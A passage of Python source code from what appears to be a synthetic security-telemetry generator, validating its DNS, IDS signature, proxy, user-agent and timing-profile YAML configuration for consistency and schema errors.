        result.files_checked = len(overlay_yaml_files)
        return overlay_yaml_files, True

    return overlay_yaml_files, False


def _validate_effective_configuration(
    result: ValidationResult,
    directories: tuple[Path, Path, Path, Path],
    overlay_yaml_files: list[Path],
    _prechecked_overlay_files: int,
) -> ValidationResult:
    """Load effective data once and run domain checks in their existing order."""
    activity_dir, personas_dir, formats_dir, evaluation_dir = directories
    # Load all data through overlay-aware loaders for consistency.
    # Every config file should be loaded via its loader (not raw yaml.safe_load)
    # so that overlay customizations are visible to validation.
    from evidenceforge.config.observation_profiles import load_observation_profiles
    from evidenceforge.generation.activity.application_catalog import load_catalog
    from evidenceforge.generation.activity.auth_noise import load_auth_noise_config
    from evidenceforge.generation.activity.calltrace_patterns import load_calltrace_config
    from evidenceforge.generation.activity.command_parameter_pools import (
        load_command_parameter_pools,
    )
    from evidenceforge.generation.activity.create_remote_thread_patterns import (
        load_create_remote_thread_config,
        load_create_remote_thread_patterns,
    )
    from evidenceforge.generation.activity.dns_registry import load_dns_registry
    from evidenceforge.generation.activity.email_background import load_email_background
    from evidenceforge.generation.activity.endpoint_noise import load_endpoint_noise
    from evidenceforge.generation.activity.executable_provenance import (
        load_executable_provenance,
    )
    from evidenceforge.generation.activity.external_actor_profiles import (
        load_external_actor_profiles,
    )
    from evidenceforge.generation.activity.host_activity_profiles import (
        load_host_activity_profiles,
    )
    from evidenceforge.generation.activity.ids_signatures import load_ids_signatures
    from evidenceforge.generation.activity.mail_public_identities import (
        load_mail_public_identities,
    )
    from evidenceforge.generation.activity.process_access_patterns import (
        load_process_access_patterns,
    )
    from evidenceforge.generation.activity.process_lifetimes import load_process_lifetimes
    from evidenceforge.generation.activity.process_network import load_process_network_map
    from evidenceforge.generation.activity.process_output_profiles import (
        load_process_output_profiles,
    )
    from evidenceforge.generation.activity.proxy_phase_profiles import load_proxy_phase_profiles
    from evidenceforge.generation.activity.proxy_uri import load_proxy_uri_templates
    from evidenceforge.generation.activity.proxy_user_agents import load_proxy_user_agents
    from evidenceforge.generation.activity.public_dns_profiles import load_public_dns_profiles
    from evidenceforge.generation.activity.public_identity_profiles import (
        load_public_identity_profiles,
    )
    from evidenceforge.generation.activity.runtime_executable_profiles import (
        load_runtime_executable_profiles,
    )
    from evidenceforge.generation.activity.site_maps import load_site_maps
    from evidenceforge.generation.activity.smb_profiles import load_smb_profiles
    from evidenceforge.generation.activity.spawn_rules import load_spawn_rules
    from evidenceforge.generation.activity.suspicious_benign_config import (
        load_suspicious_benign,
    )
    from evidenceforge.generation.activity.system_processes import load_system_processes
    from evidenceforge.generation.activity.timing_profiles import load_timing_profiles
    from evidenceforge.generation.activity.tls_realism import load_tls_realism
    from evidenceforge.generation.activity.traffic_profiles import load_traffic_profiles
    from evidenceforge.generation.activity.web_session_profiles import (
        is_safe_http_header_value,
        is_safe_http_method,
        is_safe_http_path,
        is_safe_mime_type,
        load_web_session_profiles,
    )
    from evidenceforge.generation.activity.windows_auth_realism import load_windows_auth_realism
    from evidenceforge.generation.storage_world import _load_catalog_config

    dns_data = load_dns_registry()
    public_dns_profiles_data = load_public_dns_profiles()
    ids_data = load_ids_signatures()
    catalog_data = load_catalog()
    traffic_data = load_traffic_profiles()
    spawn_data = load_spawn_rules()
    process_net_data = load_process_network_map()
    email_background_data = load_email_background()
    mail_public_identities_data = load_mail_public_identities()
    external_actor_profiles_data = load_external_actor_profiles()
    public_identity_profiles_data = load_public_identity_profiles()
    suspicious_benign_data = load_suspicious_benign()
    command_parameter_pools_data = load_command_parameter_pools()
    process_access_data = load_process_access_patterns()
    calltrace_config = load_calltrace_config()
    auth_noise_data = load_auth_noise_config()
    create_remote_thread_data = load_create_remote_thread_patterns()
    create_remote_thread_config = load_create_remote_thread_config()
    proxy_phase_profiles_data = load_proxy_phase_profiles()
    proxy_data = load_proxy_uri_templates()
    proxy_ua_data = load_proxy_user_agents()
    site_data = load_site_maps()
    sys_proc_data = load_system_processes()
    endpoint_noise_data = load_endpoint_noise()
    host_activity_profiles_data = load_host_activity_profiles()
    observation_profiles_data = load_observation_profiles()
    tls_realism_data = load_tls_realism()
    windows_auth_data = load_windows_auth_realism()
    timing_profiles_data = deepcopy(load_timing_profiles())
    web_session_profiles_data = load_web_session_profiles()
    from evidenceforge.generation.activity.macos_endpoint_security_profiles import (
        load_macos_endpoint_security_profile,
    )
    from evidenceforge.generation.activity.macos_execution_metadata import (
        load_macos_execution_metadata_profile,
    )
    from evidenceforge.generation.activity.macos_installed_files import (
        load_macos_installed_file_profile,
    )
    from evidenceforge.generation.activity.macos_unified_log_profiles import (
        load_macos_unified_log_profiles,
    )

    try:
        load_macos_endpoint_security_profile()
    except ValidationError as exc:
        result.issues.append(
            Issue("ERROR", "macos_endpoint_security_profiles.yaml", f"invalid ES profile: {exc}")
        )
    try:
        load_macos_execution_metadata_profile()
    except ValidationError as exc:
        result.issues.append(
            Issue(
                "ERROR",
                "macos_execution_metadata.yaml",
                f"invalid execution metadata profile: {exc}",
            )
        )
    try:
        load_macos_installed_file_profile()
    except ValidationError as exc:
        result.issues.append(
            Issue("ERROR", "macos_installed_files.yaml", f"invalid installed-file profile: {exc}")
        )
    try:
        load_macos_unified_log_profiles()
    except ValidationError as exc:
        result.issues.append(
            Issue("ERROR", "macos_unified_log_profiles.yaml", f"invalid native log profile: {exc}")
        )
    try:
        load_smb_profiles()
    except ValidationError as exc:
        result.issues.append(
            Issue(
                "ERROR",
                "smb_profiles.yaml",
                f"invalid SMB profiles config: {exc}",
            )
        )
    try:
        load_process_output_profiles()
    except ValidationError as exc:
        result.issues.append(
            Issue(
                "ERROR",
                "process_output_profiles.yaml",
                f"invalid process output profile: {exc}",
            )
        )
    try:
        load_executable_provenance()
    except ValidationError as exc:
        result.issues.append(
            Issue(
                "ERROR",
                "executable_provenance.yaml",
                f"invalid executable provenance policy: {exc}",
            )
        )
    try:
        load_process_lifetimes()
    except ValidationError as exc:
        result.issues.append(
            Issue(
                "ERROR",
                "process_lifetimes.yaml",
                f"invalid process lifetime table: {exc}",
            )
        )
    try:
        load_runtime_executable_profiles()
    except ValidationError as exc:
        result.issues.append(
            Issue(
                "ERROR",
                "runtime_executable_profiles.yaml",
                f"invalid runtime executable profile: {exc}",
            )
        )
    storage_catalog_data = _load_catalog_config()

    _validate_proxy_phase_profiles(result, proxy_phase_profiles_data)
    _validate_storage_catalog(result, storage_catalog_data)

    # Collect file count (package + overlay)
    yaml_files: list[Path] = []
    for d in [activity_dir, personas_dir, formats_dir, evaluation_dir]:
        if d.is_dir():
            yaml_files.extend(d.glob("*.yaml"))
    result.files_checked = len(yaml_files) + max(len(overlay_yaml_files), _prechecked_overlay_files)

    # --- Checks 1-2: YAML Health (package files) ---
    for path in yaml_files:
        data, err = _safe_load_yaml(path)
        if err:
            result.issues.append(Issue("ERROR", path.name, f"YAML parse error: {err}"))
        elif data is None:
            result.issues.append(Issue("ERROR", path.name, "File is empty"))

    dns = _validate_dns_and_ids(
        dns_data=dns_data,
        ids_data=ids_data,
        proxy_data=proxy_data,
        proxy_ua_data=proxy_ua_data,
        result=result,
        site_data=site_data,
        tls_realism_data=tls_realism_data,
    )

    _validate_timing_profiles(
        dns_domain_set=dns.dns_domain_set,
        domains=dns.domains,
        proxy_domains=dns.proxy_domains,
        result=result,
        site_domains=dns.site_domains,
        site_referenced_hosts=dns.site_referenced_hosts,
        timing_profiles_data=timing_profiles_data,
    )

    _validate_web_profiles(
        is_safe_http_header_value=is_safe_http_header_value,
        is_safe_http_method=is_safe_http_method,
        is_safe_http_path=is_safe_http_path,
        is_safe_mime_type=is_safe_mime_type,
        result=result,
        web_session_profiles_data=web_session_profiles_data,
    )

    all_traffic_entries, persona_names, persona_traffic = _validate_traffic_profiles(
        all_dns_tags=dns.all_dns_tags,
        personas_dir=personas_dir,
        process_net_data=process_net_data,
        result=result,
        tls_realism_data=tls_realism_data,
        traffic_data=traffic_data,
    )

    apps = _validate_applications(
        catalog_data=catalog_data,
        persona_names=persona_names,
        result=result,
    )

    _validate_process_chains(
        apps=apps,
        process_net_data=process_net_data,
        result=result,
        spawn_data=spawn_data,
        sys_proc_data=sys_proc_data,
    )

    all_merged_personas = _validate_personas(
        apps=apps,
        persona_names=persona_names,
        persona_traffic=persona_traffic,
        result=result,
    )

    _validate_reachability(
        all_dns_tags=dns.all_dns_tags,
        all_traffic_entries=all_traffic_entries,
        apps=apps,
        domains=dns.domains,
        persona_names=persona_names,
        process_net_data=process_net_data,
        result=result,
    )

    _validate_evaluation_rules(
        evaluation_dir=evaluation_dir,
        formats_dir=formats_dir,
        result=result,
    )

    _validate_merged_schemas(
        all_merged_personas=all_merged_personas,
        apps=apps,
        auth_noise_data=auth_noise_data,
        calltrace_config=calltrace_config,
        command_parameter_pools_data=command_parameter_pools_data,
        create_remote_thread_config=create_remote_thread_config,
        create_remote_thread_data=create_remote_thread_data,
        domains=dns.domains,
        email_background_data=email_background_data,
        endpoint_noise_data=endpoint_noise_data,
        external_actor_profiles_data=external_actor_profiles_data,
        host_activity_profiles_data=host_activity_profiles_data,
        mail_public_identities_data=mail_public_identities_data,
        observation_profiles_data=observation_profiles_data,
        process_access_data=process_access_data,
        process_net_data=process_net_data,
        proxy_ua_data=proxy_ua_data,
        public_dns_profiles_data=public_dns_profiles_data,
        public_identity_profiles_data=public_identity_profiles_data,
        result=result,
        spawn_data=spawn_data,
        suspicious_benign_data=suspicious_benign_data,
        sys_proc_data=sys_proc_data,
        traffic_data=traffic_data,
        windows_auth_data=windows_auth_data,
    )

    _validate_web_scan_ids(
        _record_ids_rule_identity=dns.record_ids_rule_identity,
        _validate_ids_numeric_field=dns.validate_ids_numeric_field,
        _validate_ids_signature_predicate=dns.validate_ids_signature_predicate,
        result=result,
    )

    _validate_rsat_tools(
        result=result,
    )

    _validate_secret_families(result)
    _validate_payload_families(result)

    seen_issues: set[tuple[str, str, str]] = set()
    deduped: list[Issue] = []
    for issue in result.issues:
        key = (issue.severity, issue.file, issue.message)
        if key not in seen_issues:
            seen_issues.add(key)
            deduped.append(issue)
    result.issues = deduped

    return result


def _get_persona_names(personas_dir: Path) -> set[str]:
    """Get set of all persona names from the personas directory."""
    from evidenceforge.utils.personas import load_builtin_personas

    return {p["name"] for p in load_builtin_personas() if "name" in p}


def _extract_field_refs(rule: dict) -> list[str]:
    """Extract field name references from a co_occurrence or distribution rule."""
    fields = []
    # Distribution rules have a "field" key
    if "field" in rule:
        fields.append(rule["field"])
    # Co-occurrence rules have "condition" fields and "checks" with "field"
    if "condition" in rule:
        for key in rule["condition"]:
            if key != "exclude":
                fields.append(key)
    if "checks" in rule:
        for check in rule["checks"]:
            if "field" in check:
                fields.append(check["field"])
    return fields


@dataclass(frozen=True)
class _DnsValidationState:
    """DNS indexes and shared IDS rule checks retained for later domains."""

    record_ids_rule_identity: Callable[..., None]
    validate_ids_numeric_field: Callable[..., None]
    validate_ids_signature_predicate: Callable[..., None]
    all_dns_tags: set[str]
    dns_domain_set: set[str]
    domains: list[dict[str, Any]]
    proxy_domains: set[str]
    site_domains: set[str]
    site_referenced_hosts: set[str]


def _validate_unknown_source_user_agents(result: ValidationResult, data: dict[str, Any]) -> None:
    """Validate the optional unmodeled-client presentation policy."""
    if "unknown_source" not in data:
        return
    from evidenceforge.config.schemas import UnknownSourceUserAgentProfile

    try:
        UnknownSourceUserAgentProfile.model_validate(data["unknown_source"])
    except ValidationError:
        result.issues.append(
            Issue(
                "ERROR", "proxy_user_agents.yaml", "unknown_source must contain valid user_agents"
            )
        )


def _validate_dns_and_ids(
    *,
    dns_data: dict[str, Any],
    ids_data: dict[str, Any],
    proxy_data: dict[str, Any],
    proxy_ua_data: dict[str, Any],
    result: ValidationResult,
    site_data: dict[str, Any],
    tls_realism_data: dict[str, Any],
) -> _DnsValidationState:
    """Validate dns and ids in the established diagnostic order."""
    # --- Checks 3-6: DNS Registry Integrity ---
    # Read valid tags from the YAML data (data-driven, extensible via overlay)
    valid_dns_tags = frozenset(dns_data.get("valid_tags", {}).keys())
    domains = dns_data.get("domains", [])
    seen_domains: dict[str, int] = {}
    dns_domain_set: set[str] = set()
    all_dns_tags: set[str] = set()

    for i, entry in enumerate(domains):
        domain = entry.get("domain", "")
        tags = entry.get("tags", [])
        ips = entry.get("ips", [])

        # Check 3: Duplicate domains
        if domain in seen_domains:
            result.issues.append(
                Issue("ERROR", "dns_registry.yaml", f'Duplicate domain "{domain}"')
            )
        seen_domains[domain] = i
        dns_domain_set.add(domain)

        # Check 4: Empty tags
        if not tags:
            result.issues.append(
                Issue("ERROR", "dns_registry.yaml", f'Domain "{domain}" has empty tags')
            )

        # Check 5: Empty IPs
        if not ips:
            result.issues.append(
                Issue("ERROR", "dns_registry.yaml", f'Domain "{domain}" has empty IPs')
            )

        # Check 6: Invalid tags
        for tag in tags:
            all_dns_tags.add(tag)
            if tag not in valid_dns_tags:
                result.issues.append(
                    Issue(
                        "WARNING", "dns_registry.yaml", f'Domain "{domain}" has invalid tag "{tag}"'
                    )
                )

    ids_rule_identities: dict[tuple[int, int], tuple[str, str]] = {}

    def _record_ids_rule_identity(
        file_name: str,
        sid: object,
        gid: object,
        message: object,
    ) -> None:
        """Track Snort gid/sid identity so one rule ID cannot name multiple rules."""
        if not isinstance(sid, int) or not isinstance(gid, int) or not isinstance(message, str):
            return
        key = (gid, sid)
        normalized_message = " ".join(message.split())
        existing = ids_rule_identities.get(key)
        if existing is None:
            ids_rule_identities[key] = (normalized_message, file_name)
            return
        existing_message, existing_file = existing
        if existing_message != normalized_message:
            result.issues.append(
                Issue(
                    "ERROR",
                    file_name,
                    f"IDS rule gid/sid [{gid}:{sid}] message conflicts with {existing_file}: "
                    f"{normalized_message!r} != {existing_message!r}",
                )
            )

    def _validate_ids_numeric_field(
        file_name: str,
        context: str,
        signature: dict[str, object],
        field_name: str,
        *,
        required: bool = False,
        minimum: int = 1,
    ) -> None:
        """Validate IDS numeric fields that generation later casts with int()."""
        value = signature.get(field_name)
        if value is None and not required:
            return
        if not isinstance(value, int) or value < minimum:
            requirement = (
                f"a positive integer (>= {minimum})" if minimum > 1 else "a positive integer"
            )
            result.issues.append(
                Issue(
                    "ERROR",
                    file_name,
                    f"{context} {field_name} must be {requirement}, got {value!r}",
                )
            )

    def _validate_ids_signature_predicate(
        file_name: str,
        context: str,
        signature: dict[str, object],
    ) -> None:
        """Validate structured IDS semantic requirements at every config boundary."""

        predicate = signature.get("predicate")
        if predicate is None and signature.get("inspection") is not None:
            predicate = {"inspection": signature["inspection"]}
        if predicate is None:
            return
        try:
            IdsSignaturePredicateSpec.model_validate(predicate)
        except ValidationError as exc:
            result.issues.append(
                Issue(
                    "ERROR",
                    file_name,
                    f"{context} has invalid predicate: {exc.errors(include_url=False)}",
                )
            )

    # --- IDS Signature Integrity ---
    for i, sig in enumerate(ids_data.get("signatures", [])):
        sid = sig.get("sid", f"entry #{i + 1}") if isinstance(sig, dict) else f"entry #{i + 1}"
        if not isinstance(sig, dict):
            result.issues.append(
                Issue("ERROR", "ids_signatures.yaml", f"Signature {sid} must be a mapping")
            )
            continue
        for required in ("sid", "rev", "message", "classification", "priority", "proto"):
            if required not in sig:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "ids_signatures.yaml",
                        f"Signature {sid} missing required field {required}",
                    )
                )
        proto = sig.get("proto")
        if proto not in {"tcp", "udp", "icmp"}:
            result.issues.append(
                Issue(
                    "ERROR",
                    "ids_signatures.yaml",
                    f"Signature {sid} has invalid proto {proto!r}",
                )
            )
        if "baseline_fp_allowed" in sig and not isinstance(sig["baseline_fp_allowed"], bool):
            result.issues.append(
                Issue(
                    "ERROR",
                    "ids_signatures.yaml",
                    f"Signature {sid} baseline_fp_allowed must be a boolean",
                )
            )
        alert_policy = sig.get("alert_policy")
        if alert_policy is not None and alert_policy != "every":
            try:
                IdsAlertPolicySpec.model_validate(alert_policy)
            except ValidationError as exc:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "ids_signatures.yaml",
                        f"Signature {sid} has invalid alert_policy: {exc.errors(include_url=False)}",
                    )
                )
        gid = sig.get("gid", 1)
        _validate_ids_numeric_field(
            "ids_signatures.yaml", f"Signature {sid}", sig, "sid", required=True
        )
        _validate_ids_numeric_field(
            "ids_signatures.yaml", f"Signature {sid}", sig, "rev", required=True
        )
        _validate_ids_numeric_field(
            "ids_signatures.yaml", f"Signature {sid}", sig, "priority", required=True
        )
        _validate_ids_numeric_field("ids_signatures.yaml", f"Signature {sid}", sig, "gid")
        _validate_ids_signature_predicate("ids_signatures.yaml", f"Signature {sid}", sig)
        _record_ids_rule_identity("ids_signatures.yaml", sig.get("sid"), gid, sig.get("message"))
        templates = sig.get("dns_query_templates")
        if templates is not None:
            if proto not in {"udp", "tcp"} or sig.get("dst_port") != 53:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "ids_signatures.yaml",
                        f"Signature {sid} defines dns_query_templates but is not a DNS signature",
                    )
                )
            elif not isinstance(templates, list) or not templates:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "ids_signatures.yaml",
                        f"Signature {sid} dns_query_templates must be a non-empty list",
                    )
                )
            else:
                for template in templates:
                    if not isinstance(template, str):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "ids_signatures.yaml",
                                f"Signature {sid} DNS template {template!r} must be a string",
                            )
                        )
                        continue
                    from evidenceforge.generation.activity.ids_signatures import (
                        validate_dns_query_template,
                    )

                    template_error = validate_dns_query_template(template)
                    if template_error is not None:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "ids_signatures.yaml",
                                f"Signature {sid} DNS template {template!r} {template_error}",
                            )
                        )

    # --- Checks 7-10: DNS → Downstream Cascade ---
    # proxy_data and site_data loaded above via overlay-aware loaders
    proxy_domains = (
        set(proxy_data.get("domains", {}).keys())
        if isinstance(proxy_data.get("domains"), dict)
        else set()
    )
    site_domains = (
        set(site_data.get("domains", {}).keys())
        if isinstance(site_data.get("domains"), dict)
        else set()
    )
    site_referenced_hosts: set[str] = set()
    if isinstance(site_data.get("domains"), dict):
        for site_domain, site_config in site_data.get("domains", {}).items():
            site_referenced_hosts.add(site_domain)
            if not isinstance(site_config, dict):
                continue
            site_referenced_hosts.update(
                str(host) for host in site_config.get("cdn_domains", []) if host
            )
            for page in site_config.get("pages", []):
                if not isinstance(page, dict):
                    continue
                for subresource in page.get("subresources", []):
                    if isinstance(subresource, dict) and subresource.get("host"):
                        site_referenced_hosts.add(str(subresource["host"]))

    # Check 7: Orphaned proxy templates
    for domain in proxy_domains - dns_domain_set:
        result.issues.append(
            Issue(
                "WARNING",
                "proxy_uri_templates.yaml",
                f'Domain "{domain}" not found in dns_registry',
            )
        )
    _INFRA_PROXY_CLASSES = {
        "crl",
        "ocsp",
        "software_update",
        "telemetry",
        "windows_trust_list",
        "windows_update",
    }
    _GENERIC_BROWSER_PATHS = {
        "/login",
        "/signin",
        "/favicon.ico",
        "/assets/main.css",
        "/assets/app.js",
        "/dashboard",
    }
    _INFRA_CONTENT_TYPES = {
        "ocsp": {"application/ocsp-response"},
        "crl": {"application/pkix-crl"},
        "windows_update": {
            "application/octet-stream",
            "application/vnd.ms-cab-compressed",
            "application/x-cab",
        },
        "windows_trust_list": {
            "application/vnd.ms-cab-compressed",
            "application/octet-stream",
        },
        "software_update": {
            "application/json",
            "application/octet-stream",
            "application/vnd.debian.binary-package",
            "application/x-gzip",
            "text/plain",
        },
        "telemetry": {"application/json"},
    }
    for domain, entry in proxy_data.get("domains", {}).items():
        if not isinstance(entry, dict):
            result.issues.append(
                Issue(
                    "ERROR",
                    "proxy_uri_templates.yaml",
                    f'Domain "{domain}" entry must be a mapping',
                )
            )
            continue
        paths = entry.get("paths", [])
        methods = entry.get("methods", [])
        content_types = entry.get("content_types")
        domain_class = entry.get("domain_class")
        referrer_policy = entry.get("referrer_policy", "normal")
        source_system_types = entry.get("source_system_types")
        if not isinstance(paths, list) or not paths:
            result.issues.append(
                Issue(
                    "ERROR",
                    "proxy_uri_templates.yaml",
                    f'Domain "{domain}" must define a non-empty paths list',
                )
            )
        if not isinstance(methods, list) or not methods:
            result.issues.append(
                Issue(
                    "ERROR",
                    "proxy_uri_templates.yaml",
                    f'Domain "{domain}" must define a non-empty methods list',
                )
            )
        if content_types is not None and (
            not isinstance(content_types, list) or len(content_types) != len(paths)
        ):
            result.issues.append(
                Issue(
                    "ERROR",
                    "proxy_uri_templates.yaml",
                    f'Domain "{domain}" content_types must be a list matching paths length',
                )
            )
        if referrer_policy not in {"normal", "none"}:
            result.issues.append(
                Issue(
                    "ERROR",
                    "proxy_uri_templates.yaml",
                    f'Domain "{domain}" has invalid referrer_policy "{referrer_policy}"',
                )
            )
        if source_system_types is not None:
            valid_source_types = {"workstation", "server", "domain_controller"}
            observed_types = (
                {str(value) for value in source_system_types}
                if isinstance(source_system_types, list)
                else set()
            )
            if not observed_types or not observed_types.issubset(valid_source_types):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "proxy_uri_templates.yaml",
                        f'Domain "{domain}" has invalid source_system_types',
                    )
                )
        if domain_class in _INFRA_PROXY_CLASSES:
            if referrer_policy != "none":
                result.issues.append(
                    Issue(
                        "ERROR",
                        "proxy_uri_templates.yaml",
                        f'Domain "{domain}" class "{domain_class}" must set referrer_policy: none',
                    )
                )
            default_content_type = entry.get("content_type", "")
            allowed_types = _INFRA_CONTENT_TYPES[domain_class]
            observed_types = set(content_types or [default_content_type])
            for content_type in observed_types:
                if content_type not in allowed_types:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "proxy_uri_templates.yaml",
                            f'Domain "{domain}" class "{domain_class}" has unsuitable content type "{content_type}"',
                        )
                    )
            for path in paths:
                if path in _GENERIC_BROWSER_PATHS or path.endswith(
                    (".css", ".js", ".ico", ".jpeg", ".jpg", ".png", ".webp", ".woff2")
                ):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "proxy_uri_templates.yaml",
                            f'Domain "{domain}" class "{domain_class}" uses browser-like path "{path}"',
                        )
                    )
    _validate_unknown_source_user_agents(result, proxy_ua_data)
    browser_families = proxy_ua_data.get("browser_process_families", {})
    from evidenceforge.config.schemas import BrowserProfileRoots

    browser_roots = proxy_ua_data.get("browser_profile_roots", {})
    if not isinstance(browser_roots, dict):
        result.issues.append(
            Issue("ERROR", "proxy_user_agents.yaml", "Browser profile roots must be a mapping")
        )
    else:
        for family, roots in browser_roots.items():
            try:
                BrowserProfileRoots.model_validate(roots)
            except ValidationError:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "proxy_user_agents.yaml",
                        f"Invalid browser profile roots for {family}",
                    )
                )
    if not isinstance(browser_families, dict):
        result.issues.append(
            Issue("ERROR", "proxy_user_agents.yaml", "Browser process families must be a mapping")
        )
        browser_families = {}
    seen_executables: set[str] = set()
    for family, executables in browser_families.items():
        if (
            family not in {"chrome", "edge", "firefox", "safari", "opera"}
            or not isinstance(executables, list)
            or not executables
            or any(type(exe) is not str or not exe.strip() for exe in executables)
        ):
            result.issues.append(
                Issue("ERROR", "proxy_user_agents.yaml", "Invalid browser process family aliases")
            )
            continue
        aliases = {exe.casefold() for exe in executables}
        if len(aliases) != len(executables) or seen_executables.intersection(aliases):
            result.issues.append(
                Issue("ERROR", "proxy_user_agents.yaml", "Browser process aliases must be unique")
            )
        seen_executables.update(aliases)
    proxy_ua_hosts: set[str] = set()
    if isinstance(proxy_ua_data.get("domain_overrides"), dict):
        for override in proxy_ua_data.get("domain_overrides", {}).values():
            if not isinstance(override, dict):
                continue
            proxy_ua_hosts.update(str(host) for host in override.get("hosts", []) if host)
    for domain in proxy_ua_hosts - dns_domain_set:
        result.issues.append(
            Issue(
                "WARNING",
                "proxy_user_agents.yaml",
                f'Domain override host "{domain}" not found in dns_registry',
            )
        )
    ocsp_responder_hosts: set[str] = set()
    for responder in tls_realism_data.get("ocsp", {}).get("responders", []):
        if not isinstance(responder, dict):
            continue
        ocsp_responder_hosts.update(str(host) for host in responder.get("domains", []) if host)
    for domain in ocsp_responder_hosts - dns_domain_set:
        result.issues.append(
            Issue(
                "WARNING",
                "tls_realism.yaml",
                f'OCSP responder host "{domain}" not found in dns_registry',
            )
        )
    return _DnsValidationState(
        record_ids_rule_identity=_record_ids_rule_identity,
        validate_ids_numeric_field=_validate_ids_numeric_field,
        validate_ids_signature_predicate=_validate_ids_signature_predicate,
        all_dns_tags=all_dns_tags,
        dns_domain_set=dns_domain_set,
        domains=domains,
        proxy_domains=proxy_domains,
        site_domains=site_domains,
        site_referenced_hosts=site_referenced_hosts,
    )


def _validate_timing_profiles(
    *,
    dns_domain_set: set[str],
    domains: list[dict[str, Any]],
    proxy_domains: set[str],
    result: ValidationResult,
    site_domains: set[str],
    site_referenced_hosts: set[str],
    timing_profiles_data: dict[str, Any],
) -> None:
    """Validate timing profiles in the established diagnostic order."""
    # --- Timing profile integrity ---
    valid_timing_classes = {
        "same_observation",
        "source_latency",
        "causal_prerequisite",
        "human_workflow",
        "burst_fanout",
        "periodic",
        "teardown",
    }
    relationships = timing_profiles_data.get("relationships", {})
    if not isinstance(relationships, dict):
        result.issues.append(
            Issue("ERROR", "timing_profiles.yaml", "relationships must be a mapping")
        )
    else:
        for rel_name, rel_data in relationships.items():
            if not isinstance(rel_data, dict):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f'Relationship "{rel_name}" must be a mapping',
                    )
                )
                continue
            rel_class = rel_data.get("class")
            if rel_class not in valid_timing_classes:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f'Relationship "{rel_name}" has invalid class "{rel_class}"',
                    )
                )
            position = rel_data.get("position")
            if position not in {"before", "after"}:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f'Relationship "{rel_name}" has invalid position "{position}"',
                    )
                )
            min_ms = rel_data.get("min_ms")
            max_ms = rel_data.get("max_ms")
            if not isinstance(min_ms, int) or min_ms < 0:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f'Relationship "{rel_name}" min_ms must be a non-negative integer',
                    )
                )
            if not isinstance(max_ms, int) or max_ms < 0:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f'Relationship "{rel_name}" max_ms must be a non-negative integer',
                    )
                )
            if rel_name == "posix.foreground_shell_resume" and (
                type(min_ms) is not int or min_ms <= 0
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        "posix.foreground_shell_resume requires a positive min_ms",
                    )
                )
            if isinstance(min_ms, int) and isinstance(max_ms, int) and max_ms < min_ms:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f'Relationship "{rel_name}" max_ms must be greater than or equal to min_ms',
                    )
                )

    ssh_authentication = timing_profiles_data.get("ssh_authentication", {})
    if not isinstance(ssh_authentication, dict):
        result.issues.append(
            Issue("ERROR", "timing_profiles.yaml", "ssh_authentication must be a mapping")
        )
    else:
        ssh_profiles = ssh_authentication.get("profiles")
        if not isinstance(ssh_profiles, dict):
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "ssh_authentication.profiles must be a mapping",
                )
            )
            ssh_profiles = {}

        def validate_ssh_range(path: str, value: object) -> None:
            if not isinstance(value, dict):
                result.issues.append(
                    Issue("ERROR", "timing_profiles.yaml", f"{path} must be a mapping")
                )
                return
            minimum = value.get("min")
            maximum = value.get("max")
            for bound_name, bound in (("min", minimum), ("max", maximum)):
                if not isinstance(bound, int) or isinstance(bound, bool) or bound < 0:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "timing_profiles.yaml",
                            f"{path}.{bound_name} must be a non-negative integer",
                        )
                    )
            if (
                isinstance(minimum, int)
                and not isinstance(minimum, bool)
                and isinstance(maximum, int)
                and not isinstance(maximum, bool)
                and maximum < minimum
            ):
                result.issues.append(
                    Issue("ERROR", "timing_profiles.yaml", f"{path}.max must be >= min")
                )

        for method in ("publickey", "password"):
            profile = ssh_profiles.get(method)
            profile_path = f"ssh_authentication.profiles.{method}"
            if not isinstance(profile, dict):
                result.issues.append(
                    Issue("ERROR", "timing_profiles.yaml", f"{profile_path} must be a mapping")
                )
                continue
            probabilities: list[float] = []
            for probability_name in (
                "fast_probability",
                "tail_probability",
                "cache_miss_probability",
            ):
                probability = profile.get(probability_name)
                if (
                    not isinstance(probability, int | float)
                    or isinstance(probability, bool)
                    or not math.isfinite(float(probability))
                    or not 0.0 <= float(probability) <= 1.0
                ):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "timing_profiles.yaml",
                            f"{profile_path}.{probability_name} must be finite and between 0 and 1",
                        )
                    )
                else:
                    probabilities.append(float(probability))
            if len(probabilities) >= 2 and probabilities[0] + probabilities[1] > 1.0:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f"{profile_path} fast_probability + tail_probability must be <= 1",
                    )
                )
            for range_name in ("fast_ms", "typical_ms", "tail_ms", "cache_miss_ms"):
                validate_ssh_range(f"{profile_path}.{range_name}", profile.get(range_name))

        route_profiles = ssh_authentication.get("route_rtt_ms")
        if not isinstance(route_profiles, dict):
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "ssh_authentication.route_rtt_ms must be a mapping",
                )
            )
        else:
            for route_class in ("private", "public"):
                validate_ssh_range(
                    f"ssh_authentication.route_rtt_ms.{route_class}",
                    route_profiles.get(route_class),
                )
        validate_ssh_range(
            "ssh_authentication.receiver_load_ms",
            ssh_authentication.get("receiver_load_ms"),
        )
        key_penalties = ssh_authentication.get("public_key_penalty_ms")
        if not isinstance(key_penalties, dict):
            result.issues.append(
